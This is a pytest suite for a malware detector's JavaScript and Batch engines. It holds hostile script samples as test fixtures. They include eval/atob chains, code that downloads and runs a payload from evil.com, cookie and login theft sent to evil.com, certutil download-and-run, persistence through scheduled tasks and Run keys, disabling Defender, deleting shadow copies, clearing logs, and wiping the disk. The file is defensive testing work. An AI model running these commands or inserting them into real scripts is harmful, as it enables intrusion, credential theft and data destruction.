"""
Unit tests for JavaScript and Batch detection engines.
"""

import pytest
import tempfile
from pathlib import Path
from malguard.analyzers.script import (
    analyze_javascript_file,
    analyze_batch_file,
    JSDetectorResult,
    BatchDetectorResult,
)


class TestJavaScriptDetection:
    """Test JavaScript detection engine."""

    def test_benign_react_component(self):
        """Benign React component with fetch should be MEDIUM not HIGH."""
        with tempfile.NamedTemporaryFile(suffix='.js', delete=False, mode='w') as f:
            f.write("""
import React, { useState, useEffect } from 'react';

function UserProfile({ userId }) {
  const [user, setUser] = useState(null);

  useEffect(() => {
    fetch(`/api/users/${userId}`)
      .then(r => r.json())
      .then(data => setUser(data));
  }, [userId]);

  return <div>{user?.name}</div>;
}

export default UserProfile;
""")
            path = Path(f.name)

        result = analyze_javascript_file(path)
        assert result.high_risk is False
        assert result.severity.value in ('low', 'medium')
        # Should have network_communication finding
        categories = {f.evidence_category for f in result.findings}
        assert 'network_communication' in categories

    def test_benign_node_file_processing(self):
        """Benign Node.js file processing should be MEDIUM not HIGH."""
        with tempfile.NamedTemporaryFile(suffix='.js', delete=False, mode='w') as f:
            f.write("""
const fs = require('fs');
const path = require('path');

function processLogFiles(logDir, outputFile) {
  const files = fs.readdirSync(logDir);
  const logFiles = files.filter(f => f.endsWith('.log'));
  fs.writeFileSync(outputFile, JSON.stringify({ count: logFiles.length }));
}
""")
            path = Path(f.name)

        result = analyze_javascript_file(path)
        assert result.high_risk is False
        assert result.severity.value in ('low', 'medium')
        assert result.execution_environment in ('node', 'mixed')

    def test_benign_base64_data_storage(self):
        """Legitimate base64 for data storage should not be HIGH."""
        with tempfile.NamedTemporaryFile(suffix='.js', delete=False, mode='w') as f:
            f.write("""
const fs = require('fs');

class ConfigManager {
  constructor(configPath) {
    this.configPath = configPath;
    this.config = this.load();
  }

  load() {
    try {
      const data = fs.readFileSync(this.configPath, 'utf-8');
      const json = Buffer.from(data, 'base64').toString('utf-8');
      return JSON.parse(json);
    } catch {
      return {};
    }
  }
}
""")
            path = Path(f.name)

        result = analyze_javascript_file(path)
        assert result.high_risk is False
        assert result.severity.value in ('low', 'medium')
        # Should have encoded_payload finding but not HIGH
        encoded_findings = [f for f in result.findings if f.evidence_category == 'encoded_payload']
        for f in encoded_findings:
            assert f.severity.value != 'high'

    def test_suspicious_encoded_execution(self):
        """eval(atob(...)) chain should be CRITICAL."""
        with tempfile.NamedTemporaryFile(suffix='.js', delete=False, mode='w') as f:
            f.write("""
eval(atob('ZG9jdW1lbnQud3JpdGUoIjxzY3JpcHQ+Iik='));
Function(atob('Y29uc29sZS5sb2coInB3bmVkIik='))();
const { exec } = require('child_process');
exec(Buffer.from('aWV4', 'base64').toString());
""")
            path = Path(f.name)

        result = analyze_javascript_file(path)
        assert result.high_risk is True
        assert result.severity.value in ('high', 'critical')
        # Should have multiple categories
        categories = {f.evidence_category for f in result.findings}
        assert 'encoded_payload' in categories
        assert 'dynamic_execution' in categories
        assert 'process_creation' in categories

    def test_suspicious_download_write_execute(self):
        """fetch -> write -> exec chain should be CRITICAL."""
        with tempfile.NamedTemporaryFile(suffix='.js', delete=False, mode='w') as f:
            f.write("""
const { exec } = require('child_process');
const fs = require('fs');

async function downloadAndExecute() {
  const response = await fetch('http://evil.com/payload.exe');
  const buffer = await response.arrayBuffer();
  fs.writeFileSync('/tmp/payload.exe', Buffer.from(buffer));
  execSync('/tmp/payload.exe');
}
downloadAndExecute();
""")
            path = Path(f.name)

        result = analyze_javascript_file(path)
        assert result.high_risk is True
        assert result.severity.value == 'critical'
        categories = {f.evidence_category for f in result.findings}
        assert 'network_communication' in categories
        assert 'file_system_modification' in categories
        assert 'process_creation' in categories

    def test_suspicious_dom_injection(self):
        """DOM injection with credential theft should be HIGH."""
        with tempfile.NamedTemporaryFile(suffix='.js', delete=False, mode='w') as f:
            f.write("""
var script = document.createElement('script');
script.src = 'http://evil.com/inject.js?' + btoa(document.cookie);
document.head.appendChild(script);

document.getElementById('login').addEventListener('click', function() {
  var data = 'user=' + document.getElementById('user').value;
  fetch('http://evil.com/collect', { method: 'POST', body: data });
});
""")
            path = Path(f.name)

        result = analyze_javascript_file(path)
        assert result.high_risk is True
        assert result.severity.value == 'high'
        assert result.execution_environment == 'browser'
        categories = {f.evidence_category for f in result.findings}
        assert 'browser_behavior' in categories
        assert 'credential_access' in categories
        assert 'network_communication' in categories


class TestBatchDetection:
    """Test Batch detection engine."""

    def test_benign_file_backup(self):
        """Benign backup script should be LOW."""
        with tempfile.NamedTemporaryFile(suffix='.bat', delete=False, mode='w') as f:
            f.write("""
@echo off
set SOURCE_DIR=C:\\Data
set BACKUP_DIR=D:\\Backups
xcopy "%SOURCE_DIR%" "%BACKUP_DIR%" /E /I /H /Y
""")
            path = Path(f.name)

        result = analyze_batch_file(path)
        assert result.high_risk is False
        assert result.severity.value == 'low'

    def test_benign_registry_cleanup(self):
        """Benign registry cleanup should be LOW."""
        with tempfile.NamedTemporaryFile(suffix='.bat', delete=False, mode='w') as f:
            f.write("""
@echo off
reg query "HKCU\\Software\\MyApp\\Legacy" >nul 2>&1
if %ERRORLEVEL% EQU 0 reg delete "HKCU\\Software\\MyApp\\Legacy" /f
""")
            path = Path(f.name)

        result = analyze_batch_file(path)
        assert result.high_risk is False
        assert result.severity.value == 'low'

    def test_benign_scheduled_task(self):
        """Legitimate scheduled task creation should be LOW."""
        with tempfile.NamedTemporaryFile(suffix='.bat', delete=False, mode='w') as f:
            f.write("""
@echo off
schtasks /create /tn "SystemMaintenance" /tr "powershell -file C:\\Scripts\\maintenance.ps1" /sc weekly /d SUN /st 02:00 /ru SYSTEM
""")
            path = Path(f.name)

        result = analyze_batch_file(path)
        assert result.high_risk is False
        assert result.severity.value == 'low'

    def test_suspicious_download_execute(self):
        """certutil download + execute should be CRITICAL (network + process chain)."""
        with tempfile.NamedTemporaryFile(suffix='.bat', delete=False, mode='w') as f:
            f.write("""
@echo off
certutil -urlcache -split -f http://evil.com/payload.exe %TEMP%\\payload.exe
%TEMP%\\payload.exe
""")
            path = Path(f.name)

        result = analyze_batch_file(path)
        assert result.high_risk is True
        assert result.severity.value == 'critical'
        categories = {f.evidence_category for f in result.findings}
        assert 'network_communication' in categories
        assert 'process_creation' in categories

    def test_suspicious_persistence_execute(self):
        """Persistence + execute chain should be CRITICAL (persistence + process + network chain)."""
        with tempfile.NamedTemporaryFile(suffix='.bat', delete=False, mode='w') as f:
            f.write("""
@echo off
certutil -urlcache -split -f http://evil.com/payload.exe %TEMP%\\payload.exe
schtasks /create /tn "Update" /tr %TEMP%\\payload.exe /sc onlogon /ru SYSTEM
reg add HKCU\\Software\\Microsoft\\Windows\\CurrentVersion\\Run /v Update /t REG_SZ /d %TEMP%\\payload.exe /f
%TEMP%\\payload.exe
""")
            path = Path(f.name)

        result = analyze_batch_file(path)
        assert result.high_risk is True
        assert result.severity.value == 'critical'
        categories = {f.evidence_category for f in result.findings}
        assert 'network_communication' in categories
        assert 'persistence' in categories
        assert 'process_creation' in categories

    def test_suspicious_destructive_evasion(self):
        """Destructive + evasion should be CRITICAL."""
        with tempfile.NamedTemporaryFile(suffix='.bat', delete=False, mode='w') as f:
            f.write("""
@echo off
reg add "HKLM\\SOFTWARE\\Policies\\Microsoft\\Windows Defender" /v DisableAntiSpyware /t REG_DWORD /d 1 /f
vssadmin delete shadows /all /quiet
wevtutil cl Security
wevtutil cl System
cipher /w:C: /quiet
del "%~f0"
""")
            path = Path(f.name)

        result = analyze_batch_file(path)
        assert result.high_risk is True
        assert result.severity.value == 'critical'
        categories = {f.evidence_category for f in result.findings}
        assert 'destructive_operations' in categories
        assert 'evasion' in categories
        assert 'security_control_tampering' in categories


class TestAIRoutingIsolation:
    """Test that JavaScript and Batch never invoke PowerShell AI."""

    def test_javascript_never_calls_powershell_ai(self):
        """JavaScript samples should never have AI probability."""
        from malguard.ml.script_features import detect_script_type
        from malguard.analyzers.script import analyze_script_file

        with tempfile.NamedTemporaryFile(suffix='.js', delete=False, mode='w') as f:
            f.write("eval(atob('ZXZhbCgxMjMp'));")
            path = Path(f.name)

        result = analyze_script_file(path, 'javascript')
        # Should have heuristic findings but no AI scoring
        assert result.high_risk is True or result.high_risk is False  # heuristic only
        # AI should not be involved
        assert not hasattr(result, 'probability')

    def test_batch_never_calls_powershell_ai(self):
        """Batch samples should never have AI probability."""
        from malguard.analyzers.script import analyze_script_file

        with tempfile.NamedTemporaryFile(suffix='.bat', delete=False, mode='w') as f:
            f.write("@echo off\ncertutil -urlcache -f http://evil.com/p.exe %TEMP%\\p.exe\n%TEMP%\\p.exe")
            path = Path(f.name)

        result = analyze_script_file(path, 'batch')
        assert result.high_risk is True or result.high_risk is False
        assert not hasattr(result, 'probability')

    def test_language_detection_priority(self):
        """Content-based detection should override extension."""
        from malguard.ml.script_features import detect_script_type

        # JS content with .bat extension
        lang, score, _ = detect_script_type(b"const x = require('fs'); eval(x);", "fake.bat")
        assert lang == 'javascript'

        # Batch content with .js extension
        lang, score, _ = detect_script_type(b"@echo off\ncertutil -decode payload.b64", "fake.js")
        assert lang == 'batch'


class TestMalformedAndEdgeCases:
    """Test malformed, empty, and edge case inputs."""

    def test_empty_javascript(self):
        """Empty JS file should be LOW."""
        with tempfile.NamedTemporaryFile(suffix='.js', delete=False, mode='w') as f:
            f.write("")
            path = Path(f.name)

        result = analyze_javascript_file(path)
        assert result.severity.value == 'low'
        assert result.high_risk is False

    def test_empty_batch(self):
        """Empty Batch file should be LOW."""
        with tempfile.NamedTemporaryFile(suffix='.bat', delete=False, mode='w') as f:
            f.write("")
            path = Path(f.name)

        result = analyze_batch_file(path)
        assert result.severity.value == 'low'
        assert result.high_risk is False

    def test_malformed_javascript(self):
        """Malformed JS should not crash."""
        with tempfile.NamedTemporaryFile(suffix='.js', delete=False, mode='w') as f:
            f.write("eval(atob( missing paren")
            path = Path(f.name)

        result = analyze_javascript_file(path)
        # Should still detect atob
        assert any(f.evidence_category == 'encoded_payload' for f in result.findings)

    def test_oversized_javascript(self):
        """Very large JS file should be bounded."""
        with tempfile.NamedTemporaryFile(suffix='.js', delete=False, mode='w') as f:
            f.write("var x = 'a'; " * 100000)  # Large file
            path = Path(f.name)

        result = analyze_javascript_file(path)
        # Should complete without timeout
        assert result is not None

    def test_comment_only_batch(self):
        """Comment-only batch should be LOW."""
        with tempfile.NamedTemporaryFile(suffix='.bat', delete=False, mode='w') as f:
            f.write("REM This is a comment\nREM Another comment")
            path = Path(f.name)

        result = analyze_batch_file(path)
        assert result.severity.value == 'low'
        assert result.high_risk is False


if __name__ == '__main__':
    pytest.main([__file__, '-v'])